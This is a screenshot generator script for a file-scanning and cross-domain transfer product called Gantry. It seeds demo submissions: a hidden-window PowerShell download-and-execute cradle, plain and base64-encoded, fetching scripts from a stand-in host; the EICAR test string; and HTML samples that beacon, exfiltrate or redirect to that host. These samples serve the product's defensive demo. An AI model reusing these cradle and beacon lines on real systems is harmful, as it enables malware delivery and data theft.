#!/usr/bin/env node
/**
 * Reproducible Gantry README & Docs screenshot generator.
 * Spins up an isolated temporary Gantry instance, seeds realistic demo data
 * (malicious ZIP with PowerShell & EICAR, benign PDF/text, CDR sanitization,
 * Gatekeeper evaluation, Cross-Domain Quarantine hold, External Share, and SIEM sink),
 * and captures high-DPI screenshots into docs/assets/screenshots/.
 */
import fs from 'node:fs';
import net from 'node:net';
import os from 'node:os';
import path from 'node:path';
import { spawn } from 'node:child_process';
import { fileURLToPath } from 'node:url';
import { chromium } from '@playwright/test';

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const REPO_ROOT = path.resolve(__dirname, '..', '..');
const OUT_DIR = process.env.GANTRY_SHOT_DIR || path.join(REPO_ROOT, 'docs', 'assets', 'screenshots');

const PORT = Number(process.env.GANTRY_SHOT_PORT || 18197);
const ICAP_PORT = Number(process.env.GANTRY_SHOT_ICAP_PORT || 11347);
const SMTP_PORT = Number(process.env.GANTRY_SHOT_SMTP_PORT || 12527);
const BASE_URL = `http://127.0.0.1:${PORT}`;
const ADMIN_PASS = 'gantry-demo-screenshots-2026';

function resolveGantryBinary() {
  const candidates = [
    process.env.GANTRY_BIN,
    process.env.CARGO_TARGET_DIR && path.join(process.env.CARGO_TARGET_DIR, 'release', 'gantry'),
    process.env.CARGO_TARGET_DIR && path.join(process.env.CARGO_TARGET_DIR, 'debug', 'gantry'),
    path.join(os.homedir(), '.cache', 'agent-cargo-target', 'release', 'gantry'),
    path.join(os.homedir(), '.cache', 'agent-cargo-target', 'debug', 'gantry'),
    path.join(REPO_ROOT, 'target', 'release', 'gantry'),
    path.join(REPO_ROOT, 'target', 'debug', 'gantry'),
  ].filter(Boolean);
  for (const c of candidates) {
    if (fs.existsSync(c)) return c;
  }
  throw new Error('Could not locate compiled gantry binary. Run `cargo build --bin gantry` first.');
}

function resolveChrome() {
  if (process.env.PLAYWRIGHT_CHROMIUM_EXECUTABLE_PATH) {
    return process.env.PLAYWRIGHT_CHROMIUM_EXECUTABLE_PATH;
  }
  try {
    const p = chromium.executablePath();
    if (p && fs.existsSync(p)) return p;
  } catch {}
  const cacheRoots = [
    path.join(os.homedir(), 'Library', 'Caches', 'ms-playwright'),
    path.join(os.homedir(), '.cache', 'ms-playwright'),
  ];
  for (const root of cacheRoots) {
    if (!fs.existsSync(root)) continue;
    for (const d of fs.readdirSync(root).filter((x) => x.startsWith('chromium-')).sort().reverse()) {
      for (const rel of [
        'chrome-mac-arm64/Google Chrome for Testing.app/Contents/MacOS/Google Chrome for Testing',
        'chrome-mac-x64/Google Chrome for Testing.app/Contents/MacOS/Google Chrome for Testing',
        'chrome-linux/chrome',
      ]) {
        const candidate = path.join(root, d, rel);
        if (fs.existsSync(candidate)) return candidate;
      }
    }
  }
  const macChrome = '/Applications/Google Chrome.app/Contents/MacOS/Google Chrome';
  if (fs.existsSync(macChrome)) return macChrome;
  return undefined;
}

// Build a valid minimal uncompressed ZIP archive (store method 0) in pure JS
function crc32(buf) {
  let c = 0xffffffff;
  for (let i = 0; i < buf.length; i++) {
    c ^= buf[i];
    for (let j = 0; j < 8; j++) {
      c = (c >>> 1) ^ (c & 1 ? 0xedb88320 : 0);
    }
  }
  return (c ^ 0xffffffff) >>> 0;
}

function makeZip(entries) {
  const localParts = [];
  const centralParts = [];
  let offset = 0;
  for (const { name, content } of entries) {
    const nameBuf = Buffer.from(name, 'utf8');
    const dataBuf = Buffer.isBuffer(content) ? content : Buffer.from(content, 'utf8');
    const crc = crc32(dataBuf);

    const lh = Buffer.alloc(30);
    lh.writeUInt32LE(0x04034b50, 0);
    lh.writeUInt16LE(20, 4);
    lh.writeUInt16LE(0, 6);
    lh.writeUInt16LE(0, 8);
    lh.writeUInt16LE(0, 10);
    lh.writeUInt16LE(0, 12);
    lh.writeUInt32LE(crc, 14);
    lh.writeUInt32LE(dataBuf.length, 18);
    lh.writeUInt32LE(dataBuf.length, 22);
    lh.writeUInt16LE(nameBuf.length, 26);
    lh.writeUInt16LE(0, 28);
    localParts.push(lh, nameBuf, dataBuf);

    const ch = Buffer.alloc(46);
    ch.writeUInt32LE(0x02014b50, 0);
    ch.writeUInt16LE(20, 4);
    ch.writeUInt16LE(20, 6);
    ch.writeUInt16LE(0, 8);
    ch.writeUInt16LE(0, 10);
    ch.writeUInt16LE(0, 12);
    ch.writeUInt16LE(0, 14);
    ch.writeUInt32LE(crc, 16);
    ch.writeUInt32LE(dataBuf.length, 20);
    ch.writeUInt32LE(dataBuf.length, 24);
    ch.writeUInt16LE(nameBuf.length, 28);
    ch.writeUInt16LE(0, 30);
    ch.writeUInt16LE(0, 32);
    ch.writeUInt16LE(0, 34);
    ch.writeUInt16LE(0, 36);
    ch.writeUInt32LE(0, 38);
    ch.writeUInt32LE(offset, 42);
    centralParts.push(ch, nameBuf);

    offset += lh.length + nameBuf.length + dataBuf.length;
  }
  const cd = Buffer.concat(centralParts);
  const eocd = Buffer.alloc(22);
  eocd.writeUInt32LE(0x06054b50, 0);
  eocd.writeUInt16LE(0, 4);
  eocd.writeUInt16LE(0, 6);
  eocd.writeUInt16LE(entries.length, 8);
  eocd.writeUInt16LE(entries.length, 10);
  eocd.writeUInt32LE(cd.length, 12);
  eocd.writeUInt32LE(offset, 16);
  eocd.writeUInt16LE(0, 20);
  return Buffer.concat([...localParts, cd, eocd]);
}

async function apiLogin(user, password) {
  const res = await fetch(`${BASE_URL}/api/v4/auth/login/`, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json', Origin: BASE_URL },
    body: JSON.stringify({ user, password }),
  });
  if (!res.ok) throw new Error(`Login failed for ${user}: ${res.status}`);
  const setCookie = res.headers.get('set-cookie') || '';
  return setCookie.split(';')[0];
}

/** Send something to the API, and stop if it is refused: a picture without its data says nothing. */
async function post(cookie, address, body) {
  const isForm = body instanceof FormData;
  const res = await fetch(`${BASE_URL}${address}`, {
    method: 'POST',
    headers: { Cookie: cookie, Origin: BASE_URL, ...(isForm ? {} : { 'Content-Type': 'application/json' }) },
    body: isForm ? body : JSON.stringify(body),
  });
  if (!res.ok) throw new Error(`${address}: ${res.status} ${await res.text()}`);
  return (await res.json()).api_response;
}

/** Send a mail to the gateway, one line after the other. Its last answer says what became of it. */
async function sendMail(from, to, subject, text) {
  const socket = net.connect(SMTP_PORT, '127.0.0.1');
  // An answer can come in pieces. Its last line has a space after the number.
  let came = '';
  const answer = async () => {
    for (;;) {
      const whole = /^(?:\d{3}-.*\r\n)*\d{3}(?: .*)?\r\n/.exec(came)?.[0];
      if (whole) {
        came = came.slice(whole.length);
        return whole;
      }
      came += await new Promise((done, fail) => {
        socket.once('data', (chunk) => done(chunk.toString()));
        socket.once('error', fail);
      });
    }
  };
  await answer();
  const mail = `From: ${from}\r\nTo: ${to}\r\nSubject: ${subject}\r\nContent-Type: text/plain\r\n\r\n${text}\r\n.\r\n`;
  let last = '';
  for (const line of ['HELO partner.example\r\n', `MAIL FROM:<${from}>\r\n`, `RCPT TO:<${to}>\r\n`, 'DATA\r\n', mail]) {
    socket.write(line);
    last = await answer();
    if (/^[45]/.test(last)) break;
  }
  socket.end();
  return last;
}

async function submitFile(cookie, filename, buffer, metadata) {
  const fd = new FormData();
  fd.append('bin', new Blob([buffer]), filename);
  fd.append('json', JSON.stringify(metadata));
  const res = await fetch(`${BASE_URL}/api/v4/submit/`, {
    method: 'POST',
    headers: { Cookie: cookie, Origin: BASE_URL },
    body: fd,
  });
  const json = await res.json();
  if (!res.ok) throw new Error(`Submit ${filename} failed: ${JSON.stringify(json)}`);
  return json.api_response.sid;
}

async function waitForSubmission(cookie, sid) {
  for (let i = 0; i < 60; i++) {
    const res = await fetch(`${BASE_URL}/api/v4/submission/${sid}/`, {
      headers: { Cookie: cookie },
    });
    const json = await res.json();
    if (json?.api_response?.state === 'completed') return json.api_response;
    await new Promise((r) => setTimeout(r, 250));
  }
  throw new Error(`Submission ${sid} did not complete in time`);
}

async function main() {
  fs.mkdirSync(OUT_DIR, { recursive: true });
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'gantry-screenshots-'));
  const bin = resolveGantryBinary();
  console.log(`Starting Gantry (${bin}) on ${BASE_URL} (ICAP :${ICAP_PORT})...`);

  // A log server that takes everything, so that the page shows a destination that works.
  const logs = net.createServer((socket) => socket.on('error', () => undefined).resume());
  await new Promise((done) => logs.listen(0, '127.0.0.1', done));

  // A mail server that takes everything.
  const mailServer = net.createServer((socket) => {
    let inData = false;
    let end = '';
    socket.on('error', () => undefined);
    socket.write('220 mail.agency.example ESMTP\r\n');
    socket.on('data', (chunk) => {
      const text = chunk.toString();
      if (inData) {
        // The end can come in two pieces.
        end = (end + text).slice(-5);
        if (end !== '\r\n.\r\n') return;
        inData = false;
        socket.write('250 OK\r\n');
      } else if (/^DATA/i.test(text)) {
        inData = true;
        end = '';
        socket.write('354 Go ahead\r\n');
      } else {
        socket.write(/^QUIT/i.test(text) ? '221 Bye\r\n' : '250 OK\r\n');
      }
    });
  });
  await new Promise((done) => mailServer.listen(0, '127.0.0.1', done));

  // Speaks as clamd does, and knows only the test file for antivirus programs.
  const antivirus = net.createServer((socket) => {
    let got = Buffer.alloc(0);
    socket.on('error', () => undefined);
    socket.on('data', (chunk) => {
      got = Buffer.concat([got, chunk]);
      if (got.includes('zPING\0')) socket.end('PONG\0');
      else if (got.includes('zVERSION\0')) socket.end(`ClamAV 1.4.3/27800/${new Date().toUTCString()}\0`);
      else if (got.subarray(-4).equals(Buffer.alloc(4))) {
        socket.end(got.includes('EICAR-STANDARD-ANTIVIRUS') ? 'stream: Eicar-Test-Signature FOUND\0' : 'stream: OK\0');
      }
    });
  });
  await new Promise((done) => antivirus.listen(0, '127.0.0.1', done));

  const srv = spawn(
    bin,
    [
      '--bind',
      `127.0.0.1:${PORT}`,
      '--data-dir',
      tmpDir,
      '--admin-password',
      ADMIN_PASS,
      '--icap-bind',
      `127.0.0.1:${ICAP_PORT}`,
      '--icap-upload-policy',
      'external-exchange',
      '--smtp-bind',
      `127.0.0.1:${SMTP_PORT}`,
      '--smtp-upstream',
      `127.0.0.1:${mailServer.address().port}`,
      '--smtp-allowed-domains',
      'agency.example',
    ],
    { stdio: 'ignore', env: { ...process.env, GANTRY_CLAMD_ADDR: `127.0.0.1:${antivirus.address().port}` } }
  );

  try {
    for (let i = 0; i < 60; i++) {
      try {
        if ((await fetch(`${BASE_URL}/healthz`)).ok) break;
      } catch {}
      await new Promise((r) => setTimeout(r, 250));
    }

    const adminCookie = await apiLogin('admin', ADMIN_PASS);
    // Seed secondary analyst account for realistic two-person SoD quarantine items
    await post(adminCookie, '/api/v4/user/analyst', {
        name: 'Maya Chen',
        email: 'maya.chen@agency.example',
        password: 'analyst-demo-password-2026',
        classification: 'TLP:AMBER',
        is_admin: false,
        roles: ['submission_create', 'submission_view'],
      });
    const analystCookie = await apiLogin('analyst', 'analyst-demo-password-2026');

    // Seed SIEM sink for Status screenshot
    await post(adminCookie, '/api/v4/system/sinks/', {
        name: 'SOC Sentinel CEF Forwarder',
        kind: 'cef_syslog',
        host: '127.0.0.1',
        port: logs.address().port,
        protocol: 'tcp',
        min_score: 100,
      });

    // Seed realistic submissions
    const psInner =
      "Invoke-Expression (New-Object Net.WebClient).DownloadString('http://198.51.100.42/stage2.ps1')";
    const utf16B64 = Buffer.from(psInner, 'utf16le').toString('base64');
    const psScript = [
      '# Quarterly invoice macro stager',
      `powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand ${utf16B64}`,
      '$wc = New-Object System.Net.WebClient',
      "Invoke-Expression ($wc.DownloadString('http://198.51.100.42/payload.ps1'))",
    ].join('\n');
    const eicar = 'X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*';
    const suspiciousZip = makeZip([
      { name: 'invoice-2026-Q4.ps1', content: psScript },
      { name: 'attachments/eicar-drop.com', content: eicar },
      {
        name: 'attachments/notice.html',
        content:
          '<html><body><p>Remittance advice</p><script>fetch("http://198.51.100.42/beacon")</script></body></html>',
      },
    ]);

    const malSid = await submitFile(adminCookie, 'Q4-Remittance-Bundle.zip', suspiciousZip, {
      description: 'Inbound mail gateway attachment — suspicious remittance archive',
      classification: 'TLP:AMBER',
      generate_alert: true,
    });
    const psSid = await submitFile(adminCookie, 'update-policy.ps1', Buffer.from(psScript), {
      description: 'PowerShell cradle carved from endpoint triage',
      classification: 'TLP:AMBER',
      generate_alert: true,
    });
    const htmlSid = await submitFile(
      adminCookie,
      'vendor-portal-form.html',
      Buffer.from(
        '<!doctype html><html><body><h2>Vendor Onboarding</h2><script>document.location="http://198.51.100.42/phish"</script><iframe src="https://evil.example/frame"></iframe></body></html>'
      ),
      {
        description: 'External web portal HTML submission with embedded script',
        classification: 'TLP:GREEN',
        generate_alert: true,
      }
    );
    const cleanSid = await submitFile(
      adminCookie,
      'board-minutes-2026.txt',
      Buffer.from('Quarterly Risk & Compliance Committee Minutes — Approved.\nNo active content.\n'),
      {
        description: 'Routine board briefing document',
        classification: 'TLP:CLEAR',
      }
    );

    await Promise.all([
      waitForSubmission(adminCookie, malSid),
      waitForSubmission(adminCookie, psSid),
      waitForSubmission(adminCookie, htmlSid),
      waitForSubmission(adminCookie, cleanSid),
    ]);

    // Seed two cross-domain quarantine items submitted by `analyst` so `admin` can review under SoD
    for (const item of [
      {
        filename: 'briefing-extract-secret-to-protected.csv',
        content: 'name,email,aws_key\nAlex,alex@agency.example,AKIAIOSFODNN7EXAMPLE\n',
        direction: 'high_to_low',
        source_domain: 'secret',
        target_domain: 'protected',
        classification: 'TLP:AMBER',
        target_classification: 'TLP:GREEN',
        policy: 'bidirectional-controlled',
        urgent: true,
      },
      {
        filename: 'partner-manifest-q4.html',
        content: '<html><body><p>External partner dossier</p><script>console.log("strip")</script></body></html>',
        direction: 'high_to_low',
        source_domain: 'internal',
        target_domain: 'external',
        classification: 'TLP:AMBER',
        target_classification: 'TLP:CLEAR',
        policy: 'external-exchange',
        urgent: false,
      },
    ]) {
      const fd = new FormData();
      fd.append('bin', new Blob([item.content]), item.filename);
      fd.append('filename', item.filename);
      fd.append('policy', item.policy);
      fd.append('profile', 'default');
      fd.append('source_domain', item.source_domain);
      fd.append('target_domain', item.target_domain);
      fd.append('classification', item.classification);
      fd.append('target_classification', item.target_classification);
      fd.append('retention_purpose', 'Cross-domain governance review');
      fd.append('urgent', String(item.urgent));
      await post(analystCookie, '/api/v4/transfer/submit', fd);
    }

    // Mails: three that arrive, two that are held, and one for a domain that is not ours
    const pay = 'payroll@agency.example';
    for (const [subject, text] of [
      ['Agenda for Thursday', 'See you at 10.'],
      ['Re: Agenda for Thursday', 'Thank you.'],
      ['Quote 4711', 'Please find our prices below.'],
    ]) {
      const said = await sendMail('jo@partner.example', pay, subject, text);
      if (!said.startsWith('250')) throw new Error(`A mail was not taken: ${said}`);
    }
    await sendMail('hr@partner.example', pay, 'Bank details for July', 'Card 4111 1111 1111 1111');
    await sendMail('sam@partner.example', pay, 'New starter: Alex Lee', 'Tax file number: 123 456 782');
    await sendMail('sam@partner.example', 'payroll@agency.exmaple', 'Leave form', 'Hello');

    // Seed an external dropbox share
    await post(adminCookie, '/api/v4/shares', {
        entity_name: 'APRA Regulated Entity — BankCo Pty Ltd',
        folder_label: '2026-Q4-prudential-returns',
        mode: 'write_only',
        expires_in_hours: 168,
        max_uses: 10,
        passphrase: 'demo-dropbox-passphrase',
        profile_name: 'zero-trust',
        classification: 'TLP:AMBER',
        retention_days: 90,
        retention_purpose: 'Statutory quarterly reporting intake',
      });

    const browser = await chromium.launch({ executablePath: resolveChrome() });
    const context = await browser.newContext({
      viewport: { width: 1440, height: 900 },
      deviceScaleFactor: 2,
    });
    const page = await context.newPage();

    // 00 - Login screen
    await page.goto(`${BASE_URL}/login`, { waitUntil: 'networkidle' });
    await page.waitForTimeout(300);
    await page.screenshot({ path: path.join(OUT_DIR, '00-login.png') });
    console.log('Captured 00-login.png');

    // Sign in through the real Login UI
    await page.locator('#login-username').fill('admin');
    await page.locator('#login-password').fill(ADMIN_PASS);
    await page.getByRole('button', { name: 'Sign in' }).click();
    await page.waitForSelector('h1:has-text("Overview")');
    await page.waitForTimeout(500);

    // 01 - Overview Dashboard
    await page.screenshot({ path: path.join(OUT_DIR, '01-dashboard.png') });
    console.log('Captured 01-dashboard.png');

    // 02 - Submission Detail (nested ZIP with PowerShell + EICAR + HTML)
    await page.goto(`${BASE_URL}/submission/${malSid}`, { waitUntil: 'networkidle' });
    await page.waitForTimeout(600);
    await page.screenshot({ path: path.join(OUT_DIR, '02-submission-detail.png') });
    console.log('Captured 02-submission-detail.png');

    // 03 - Clean File CDR Workbench (with real sanitized output)
    await page.goto(`${BASE_URL}/clean`, { waitUntil: 'networkidle' });
    await page.waitForTimeout(300);
    await page.locator('input[type="file"]').setInputFiles({
      name: 'Q4-Vendor-Statement.html',
      mimeType: 'text/html',
      buffer: Buffer.from(
        '<!doctype html><html><head><title>Q4 Statement</title></head><body onload="beacon()"><h1>Statement #4821</h1><script>fetch("http://198.51.100.42/exfil")</script><iframe src="https://evil.example/loader"></iframe><a href="javascript:void(0)">Download receipt</a><p>Balance due: $14,200.00</p></body></html>'
      ),
    });
    await page.getByRole('button', { name: 'Clean file', exact: true }).click();
    await page.getByText('Cleaned', { exact: true }).first().waitFor({ timeout: 30_000 });
    // Not with the message that covers the list.
    await page.getByText(/^Rebuilt /).waitFor({ state: 'hidden', timeout: 20_000 });
    await page.screenshot({ path: path.join(OUT_DIR, '03-cdr-disarm.png') });
    console.log('Captured 03-cdr-disarm.png');

    // 04 - Alerts Triage Queue & Slide-Over Drawer
    await page.goto(`${BASE_URL}/alerts`, { waitUntil: 'networkidle' });
    await page.waitForTimeout(500);
    const firstRow = page.locator('tbody tr').first();
    if (await firstRow.isVisible()) {
      await firstRow.click();
      await page.waitForTimeout(400);
    }
    await page.screenshot({ path: path.join(OUT_DIR, '04-alerts-triage.png') });
    console.log('Captured 04-alerts-triage.png');

    // 05 - Analysis Services 
    await page.goto(`${BASE_URL}/manage/services`, { waitUntil: 'networkidle' });
    await page.waitForTimeout(400);
    await page.screenshot({ path: path.join(OUT_DIR, '05-services.png') });
    console.log('Captured 05-services.png');

    // 06 - System Status (ICAP, OpenAPI 3.1, SIEM sinks)
    await page.goto(`${BASE_URL}/status`, { waitUntil: 'networkidle' });
    await page.getByText('Connections', { exact: true }).click();
    await page.getByText('SOC Sentinel CEF Forwarder').first().waitFor();
    await page.waitForTimeout(300);
    await page.screenshot({ path: path.join(OUT_DIR, '06-siem-status.png') });
    console.log('Captured 06-siem-status.png');

    // 07 - CDR Policies
    await page.goto(`${BASE_URL}/manage/policies`, { waitUntil: 'networkidle' });
    await page.waitForTimeout(400);
    await page.screenshot({ path: path.join(OUT_DIR, '07-cdr-policies.png') });
    console.log('Captured 07-cdr-policies.png');
    const hiddenData = page.getByText('Hidden sheets and data', { exact: true });
    await hiddenData.evaluate(el => el.scrollIntoView({ block: 'center' }));
    await hiddenData.locator('../..').screenshot({ path: path.join(OUT_DIR, '07-hidden-data.png') });
    console.log('Captured 07-hidden-data.png');

    // 08 - Gatekeeper Workbench (with live evaluation)
    await page.goto(`${BASE_URL}/gatekeeper`, { waitUntil: 'networkidle' });
    const check = page.getByRole('button', { name: 'Check file' });
    await check.click();
    await check.waitFor();
    await page.waitForLoadState('networkidle');
    await page.waitForTimeout(400);
    await check.evaluate((it) => it.closest('section, .g-surface')?.scrollIntoView({ block: 'start' }));
    await page.screenshot({ path: path.join(OUT_DIR, '08-gatekeeper.png') });
    console.log('Captured 08-gatekeeper.png');

    // 09 - Cross-Domain Transfers & Quarantine Queue (with pending SoD item selected)
    await page.goto(`${BASE_URL}/transfers`, { waitUntil: 'networkidle' });
    await page.waitForTimeout(500);
    const firstQItem = page.locator('text=briefing-extract-secret-to-protected.csv').first();
    await firstQItem.click();
    // High enough for the buttons under the reasons.
    await page.setViewportSize({ width: 1440, height: 980 });
    await page.getByText('Mark remediated').waitFor();
    await page.waitForTimeout(300);
    await page.getByRole('button', { name: 'Reject', exact: true }).scrollIntoViewIfNeeded();
    await page.waitForTimeout(200);
    await page.screenshot({ path: path.join(OUT_DIR, '09-transfers.png') });
    console.log('Captured 09-transfers.png');

    // 10 - Mail gateway
    await page.goto(`${BASE_URL}/status?tab=connections`, { waitUntil: 'networkidle' });
    const gateway = page.locator('section[aria-labelledby="mail-gateway"]');
    await gateway.getByText('Last problem').waitFor();
    await gateway.screenshot({ path: path.join(OUT_DIR, '10-mail-gateway.png') });
    console.log('Captured 10-mail-gateway.png');

    // 11 - A held mail
    await page.goto(`${BASE_URL}/transfers`, { waitUntil: 'networkidle' });
    await page.getByText('New starter: Alex Lee').first().click();
    await page.getByText('Part of a mail').waitFor();
    await page.setViewportSize({ width: 1440, height: 1080 });
    await page.waitForTimeout(400);
    await page.screenshot({ path: path.join(OUT_DIR, '11-held-mail.png') });
    console.log('Captured 11-held-mail.png');
    await page.setViewportSize({ width: 1440, height: 980 });

    // 12 and 13 - A released file, and the form that shares it with a partner
    const plan = new FormData();
    plan.append('bin', new Blob(['Berth 4: works from 11 to 22 January\n']), 'harbour-works.txt');
    plan.append('filename', 'harbour-works.txt');
    plan.append('policy', 'external-exchange');
    plan.append('source_domain', 'Harbour office');
    plan.append('target_domain', 'Harbour Supplies');
    plan.append('retention_purpose', 'They plan their deliveries with it');
    plan.append('classification', 'TLP:AMBER');
    plan.append('target_classification', 'TLP:CLEAR');
    const { transfer } = await post(analystCookie, '/api/v4/transfer/submit', plan);
    await post(adminCookie, `/api/v4/transfer/quarantine/${transfer.id}/review`, {
      action: 'approve',
      justification: 'Agreed with the harbour master',
    });
    await page.goto(`${BASE_URL}/transfers?id=${transfer.id}`, { waitUntil: 'networkidle' });
    const share = page.getByRole('button', { name: 'Share with a partner' });
    await share.scrollIntoViewIfNeeded();
    await page.waitForTimeout(300);
    await page.screenshot({ path: path.join(OUT_DIR, '12-released.png') });
    console.log('Captured 12-released.png');
    await share.click();
    await page.getByLabel('Who it is for').fill('Harbour Supplies');
    await page.waitForTimeout(300);
    await page.screenshot({ path: path.join(OUT_DIR, '13-share-with-a-partner.png') });
    console.log('Captured 13-share-with-a-partner.png');

    // 14 and 15 - What the partner sees, before and after the passphrase
    await page.getByLabel('Title (optional)').fill('Works in January');
    await page.getByLabel('Passphrase (optional)').fill('four grey herons');
    await page.getByRole('button', { name: 'Create share' }).click();
    const link = await page.getByText(/^http.*\/share\//).innerText();
    const partner = await (
      await browser.newContext({ viewport: { width: 640, height: 460 }, deviceScaleFactor: 2 })
    ).newPage();
    await partner.goto(link, { waitUntil: 'networkidle' });
    await partner.getByLabel('Passphrase', { exact: true }).waitFor();
    await partner.screenshot({ path: path.join(OUT_DIR, '14-partner-passphrase.png') });
    console.log('Captured 14-partner-passphrase.png');
    await partner.getByLabel('Passphrase', { exact: true }).fill('four grey herons');
    await partner.getByRole('button', { name: 'Continue' }).click();
    const download = partner.getByRole('button', { name: 'Download' });
    await download.waitFor();
    await partner.waitForTimeout(300);
    await partner.screenshot({ path: path.join(OUT_DIR, '15-partner-page.png') });
    console.log('Captured 15-partner-page.png');
    await Promise.all([partner.waitForEvent('download'), download.click()]);

    // 16 - The report about that partner
    await page.goto(`${BASE_URL}/transfers?tab=report`, { waitUntil: 'networkidle' });
    await page.getByLabel('Partner').fill('Harbour');
    await page.getByRole('button', { name: 'Show', exact: true }).click();
    await page.getByText('Agreed with the harbour master').waitFor();
    await page.setViewportSize({ width: 1440, height: 640 });
    await page.waitForTimeout(300);
    await page.screenshot({ path: path.join(OUT_DIR, '16-partner-report.png') });
    console.log('Captured 16-partner-report.png');

    // 17 - What a stop of that partner would be about
    await page.goto(`${BASE_URL}/transfers?tab=shares`, { waitUntil: 'networkidle' });
    await page.getByRole('button', { name: 'Stop a partner' }).click();
    await page.getByLabel('Partner', { exact: true }).fill('Harbour Supplies');
    await page.getByLabel('Their mail domains').fill('supplies.example');
    await page.getByRole('textbox', { name: 'Why', exact: true }).fill('Called on Friday at 18:10: somebody else reads their mail');
    await page.getByText('that would work now').waitFor();
    await page.waitForTimeout(300);
    await page.screenshot({ path: path.join(OUT_DIR, '17-stop-a-partner.png') });
    console.log('Captured 17-stop-a-partner.png');

    // 18 - What a partner sees who has sent two files, on a phone
    const answer = await page.request.post(`${BASE_URL}/api/v4/shares`, {
      headers: { 'X-XSRF-TOKEN': (await context.cookies()).find((it) => /xsrf/i.test(it.name))?.value ?? '' },
      data: { entity_name: 'Harbour Supplies', folder_label: 'Contracts for 2027', mode: 'write_only', max_uses: 5 },
    });
    const { public_url: drop } = (await answer.json()).api_response;
    const phone = await (
      await browser.newContext({ viewport: { width: 390, height: 780 }, deviceScaleFactor: 2, hasTouch: true })
    ).newPage();
    await phone.goto(new URL(drop, BASE_URL).href, { waitUntil: 'networkidle' });
    const file = (name, content) => ({ name, mimeType: 'text/plain', buffer: Buffer.from(content) });
    await phone.getByLabel('Choose files').setInputFiles([
      file('contract-2027.txt', 'The contract for the crane, as agreed.\n'),
      file('crew-hours.csv', 'name,tax file number\nAlex Lee,123 456 782\n'),
    ]);
    await phone.getByRole('button', { name: 'Upload 2 files' }).click();
    await phone.getByText('Received and cleared').waitFor();
    await phone.getByText('Somebody has to look at it first').waitFor();
    await phone.waitForTimeout(300);
    await phone.screenshot({ path: path.join(OUT_DIR, '18-partner-sent-files.png'), fullPage: true });
    console.log('Captured 18-partner-sent-files.png');

    // 19 - What Status says without an antivirus, on a server of its own
    const bareDir = fs.mkdtempSync(path.join(os.tmpdir(), 'gantry-shot-bare-'));
    const bareUrl = `http://127.0.0.1:${PORT + 1}`;
    // Keep the example independent of any scanners or mail services configured on the host.
    const bare = spawn(bin, ['--bind', `127.0.0.1:${PORT + 1}`, '--data-dir', bareDir, '--admin-password', ADMIN_PASS], {
      stdio: 'ignore',
      env: { PATH: process.env.PATH, HOME: bareDir, TMPDIR: os.tmpdir() },
    });
    try {
      for (let i = 0; i < 60; i++) {
        const answer = await fetch(`${bareUrl}/healthz`).catch(() => null);
        if (answer?.ok) break;
        await new Promise((r) => setTimeout(r, 250));
      }
      const fresh = await (
        await browser.newContext({ viewport: { width: 1280, height: 620 }, deviceScaleFactor: 2, baseURL: bareUrl })
      ).newPage();
      await fresh.goto('/login');
      await fresh.locator('#login-username').fill('admin');
      await fresh.locator('#login-password').fill(ADMIN_PASS);
      await fresh.getByRole('button', { name: 'Sign in' }).click();
      await fresh.waitForSelector('h1:has-text("Overview")');
      await fresh.goto('/status', { waitUntil: 'networkidle' });
      await fresh.getByRole('button', { name: /^Let files go without/ }).click();
      await fresh.waitForTimeout(300);
      await fresh.screenshot({ path: path.join(OUT_DIR, '19-no-antivirus.png') });
      console.log('Captured 19-no-antivirus.png');
    } finally {
      bare.kill('SIGTERM');
      fs.rmSync(bareDir, { recursive: true, force: true });
    }

    // 20 - Show the three outcomes together without connecting to a real bucket.
    const storage = await context.newPage();
    await storage.setViewportSize({ width: 1440, height: 780 });
    const scanned = new Date(Date.now() - 120_000).toISOString();
    const records = {
      id: 'records', kind: 's3', name: 'Harbour records', bucket: 'harbour-records',
      path: '', classification: 'TLP:GREEN', interval_minutes: 60, files: 3, withheld: 0,
      is_running: false, run: { finished_at: scanned, seen: 3, scanned: 2 },
      counts: { 'not-scanned': 1, 'put-away': 0, malicious: 0, spill: 1, suspicious: 0, clean: 1 },
    };
    const common = { scanned_at: scanned, heuristics: {}, is_tagged: true };
    const items = [
      { ...common, key: 'operations/roster.pdf', size: 38240, marking: 'TLP:RED', is_spill: true, verdict: 'info' },
      { ...common, key: 'suppliers/quote.docx', size: 26427, verdict: null,
        detail: 'Too many files are being looked at. Try again in a minute' },
      { ...common, key: 'public/timetable.csv', size: 4038, marking: 'TLP:CLEAR', verdict: 'info' },
    ];
    const reply = (rows) => (route) =>
      route.fulfill({ json: { api_status_code: 200, api_response: { items: rows, total: rows.length } } });
    await storage.route('**/api/v4/storage', reply([records]));
    await storage.route('**/api/v4/storage/records/objects?*', reply(items));
    await storage.goto(`${BASE_URL}/storage`, { waitUntil: 'networkidle' });
    await storage.getByText('suppliers/quote.docx').waitFor();
    await storage.screenshot({ path: path.join(OUT_DIR, '20-storage.png'), fullPage: true });
    console.log('Captured 20-storage.png');

    // 29 - Drives Earlier imports server search with totals and paging
    const drives = await context.newPage();
    await drives.setViewportSize({ width: 1280, height: 680 });
    const driveRows = [
      {
        id: 'di-47e275f92cae4d4b',
        label: 'Drive of Jo Vance, Harbour Works',
        reason: 'Quarterly pump station inspection photos',
        username: 'station:main-gate',
        policy_name: 'external-exchange',
        profile_name: 'default',
        source_domain: 'Visitors',
        target_domain: 'Site',
        classification: 'TLP:CLEAR',
        target_classification: 'TLP:GREEN',
        started_at: new Date(Date.now() - 45 * 86_400_000).toISOString(),
        copied_at: new Date(Date.now() - 45 * 86_400_000 + 120_000).toISOString(),
        visitor: { name: 'Jo Vance', organisation: 'Harbour Works', host: 'Bob Lee', station: 'Main gate' },
        counts: { files: 12, released: 11, held: 1, rejected: 0, left_out: 0, not_checked: 0, gone: 0, copied: 11 },
      },
      {
        id: 'di-19a804c2b5d17e03',
        label: 'Field camera 3 — Berth 4',
        reason: 'Crane inspection records',
        username: 'admin',
        policy_name: 'external-exchange',
        profile_name: 'default',
        source_domain: 'Camera',
        target_domain: 'Office',
        classification: 'TLP:CLEAR',
        target_classification: 'TLP:CLEAR',
        started_at: new Date(Date.now() - 92 * 86_400_000).toISOString(),
        copied_at: new Date(Date.now() - 92 * 86_400_000 + 90_000).toISOString(),
